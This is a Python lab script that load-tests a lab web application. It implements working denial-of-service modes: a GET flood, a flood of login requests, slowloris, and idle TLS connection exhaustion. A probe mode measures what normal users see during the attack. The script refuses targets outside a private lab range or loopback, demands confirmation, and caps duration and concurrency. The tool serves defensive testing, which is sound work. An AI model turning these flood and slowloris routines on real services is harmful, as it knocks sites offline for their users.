#!/usr/bin/env python3
"""Bed Board Stage 4 lab tester. Python 3 standard library only.

Talks only to a literal IP address inside the host-only lab network 192.168.167.0/24 (or loopback),
over https. Run the attack modes from the attacker VM and `probe` from a DIFFERENT machine, so the
probe has its own IP address and shows what a normal user would see while the attack runs.

  probe   a normal user: one GET every --interval seconds, reports latency and status codes
  flood   many GET requests, new TLS connection each (stresses TLS, Nginx and the app)
  login   many POST /login with a user name that does not exist (does not lock real accounts)
  slow    slowloris: many connections that send their request headers very slowly
  conns   many idle TLS connections held open

Examples:
  python3 dos-test.py probe --url https://192.168.167.140:1717 --seconds 60
  python3 dos-test.py flood --url https://192.168.167.140:1717 --seconds 30 --conc 100 --yes-lab
"""
import argparse, asyncio, collections, ipaddress, random, ssl, sys, time, urllib.parse

LAB = ipaddress.ip_network("192.168.167.0/24")
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE   # the lab certificate is self-signed


def target(url):
    u = urllib.parse.urlsplit(url)
    try:
        ip = ipaddress.ip_address(u.hostname or "")
    except ValueError:
        sys.exit("refused: give a literal IP address, not a name")
    if u.scheme != "https" or not (ip in LAB or ip.is_loopback):
        sys.exit("refused: https and an address in 192.168.167.0/24 (or loopback) only")
    return u.hostname, u.port or 443


async def request(host, port, method, path, body=b"", timeout=8):
    t0 = time.perf_counter()

    async def go():
        r, w = await asyncio.open_connection(host, port, ssl=CTX)
        head = f"{method} {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\nUser-Agent: bb-labtest\r\n"
        if body:
            head += f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n"
        w.write(head.encode() + b"\r\n" + body)
        await w.drain()
        line = await r.readline()
        w.close()
        return int(line.split()[1]) if line.startswith(b"HTTP/") else 0

    try:
        code = await asyncio.wait_for(go(), timeout)
    except Exception:
        code = "err"
    return code, time.perf_counter() - t0


class Stats:
    def __init__(self):
        self.codes, self.last, self.lat, self.start = collections.Counter(), collections.Counter(), [], time.time()

    def add(self, code, lat):
        self.codes[code] += 1
        self.lat.append(lat)


async def ticker(stats, end):
    while time.time() < end:
        await asyncio.sleep(1)
        diff = {k: v - stats.last[k] for k, v in stats.codes.items() if v != stats.last[k]}
        stats.last = collections.Counter(stats.codes)
        print(f"t={time.time() - stats.start:4.0f}s  {dict(sorted(diff.items(), key=str))}", flush=True)


def summary(stats):
    n = sum(stats.codes.values())
    ok = sum(v for k, v in stats.codes.items() if k in (200, 301, 302, 303))
    print("\n== summary ==")
    print(f"requests: {n}   answered normally (200/30x): {ok} ({100 * ok / max(n, 1):.0f}%)")
    print("by status:", dict(sorted(stats.codes.items(), key=str)))
    good = sorted(stats.lat)
    if good:
        p = lambda q: good[min(len(good) - 1, int(q * len(good)))] * 1000
        print(f"latency ms: p50={p(0.50):.0f}  p95={p(0.95):.0f}  max={good[-1] * 1000:.0f}")


async def worker(stats, end, host, port, method, path, mkbody):
    while time.time() < end:
        code, lat = await request(host, port, method, path, mkbody())
        stats.add(code, lat)


async def prober(stats, end, host, port, path, interval):
    while time.time() < end:
        code, lat = await request(host, port, "GET", path)
        stats.add(code, lat)
        await asyncio.sleep(interval)


async def slow_conn(host, port, end, st):
    try:
        r, w = await asyncio.open_connection(host, port, ssl=CTX)
    except Exception:
        st["refused"] += 1
        return
    st["open"] += 1
    try:
        w.write(b"GET /login HTTP/1.1\r\nHost: x\r\n")
        await w.drain()
        while time.time() < end:
            await asyncio.sleep(3)
            try:
                if await asyncio.wait_for(r.read(1), 0.05) is not None:
                    break                      # the server answered or closed the connection
            except asyncio.TimeoutError:
                pass
            w.write(b"X-a: b\r\n")
            await w.drain()
        else:
            st["open"] -= 1
            st["held"] += 1
            return
    except Exception:
        pass
    st["open"] -= 1
    st["cut_by_server"] += 1


async def idle_conn(host, port, end, st):
    try:
        r, w = await asyncio.open_connection(host, port, ssl=CTX)
    except Exception:
        st["refused"] += 1
        return
    st["open"] += 1
    try:
        while time.time() < end:
            try:
                if await asyncio.wait_for(r.read(1), 0.5) is not None:
                    break
            except asyncio.TimeoutError:
                pass
        else:
            st["open"] -= 1
            st["held"] += 1
            return
    except Exception:
        pass
    st["open"] -= 1
    st["cut_by_server"] += 1


async def hold(coro_fn, host, port, end, conc):
    st = collections.Counter()
    tasks = [asyncio.create_task(coro_fn(host, port, end, st)) for _ in range(conc)]
    t0 = time.time()
    while time.time() < end:
        await asyncio.sleep(1)
        print(f"t={time.time() - t0:4.0f}s  open={st['open']}  refused={st['refused']}  cut_by_server={st['cut_by_server']}", flush=True)
    await asyncio.gather(*tasks, return_exceptions=True)
    print(f"\n== summary ==\nasked for {conc} connections: {st['held'] + st['cut_by_server']} accepted, {st['refused']} refused")
    print(f"held open until the test ended: {st['held']}   cut by the server before the end: {st['cut_by_server']}")


async def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("mode", choices=["probe", "flood", "login", "slow", "conns"])
    ap.add_argument("--url", required=True)
    ap.add_argument("--seconds", type=int, default=30)
    ap.add_argument("--conc", type=int, default=50, help="parallel workers or connections (max 800)")
    ap.add_argument("--path", default="/login")
    ap.add_argument("--interval", type=float, default=0.5, help="probe: seconds between requests")
    ap.add_argument("--yes-lab", action="store_true", help="confirm that this is my own lab network")
    a = ap.parse_args()
    host, port = target(a.url)
    if a.mode != "probe" and not a.yes_lab:
        sys.exit("refused: add --yes-lab to confirm the target is your own lab VM")
    secs, conc = max(1, min(a.seconds, 300)), max(1, min(a.conc, 800))
    end = time.time() + secs
    print(f"{a.mode} -> {host}:{port} for {secs}s" + ("" if a.mode == "probe" else f" with {conc}"), flush=True)
    if a.mode == "slow":
        return await hold(slow_conn, host, port, end, conc)
    if a.mode == "conns":
        return await hold(idle_conn, host, port, end, conc)
    st = Stats()
    if a.mode == "probe":
        jobs = [prober(st, end, host, port, a.path, a.interval)]
    elif a.mode == "flood":
        jobs = [worker(st, end, host, port, "GET", a.path, lambda: b"") for _ in range(conc)]
    else:
        mk = lambda: f"username=zz_nouser_{random.randrange(10**9)}&password=wrong".encode()
        jobs = [worker(st, end, host, port, "POST", "/login", mk) for _ in range(conc)]
    await asyncio.gather(ticker(st, end), *jobs)
    summary(st)


if __name__ == "__main__":
    asyncio.run(main())
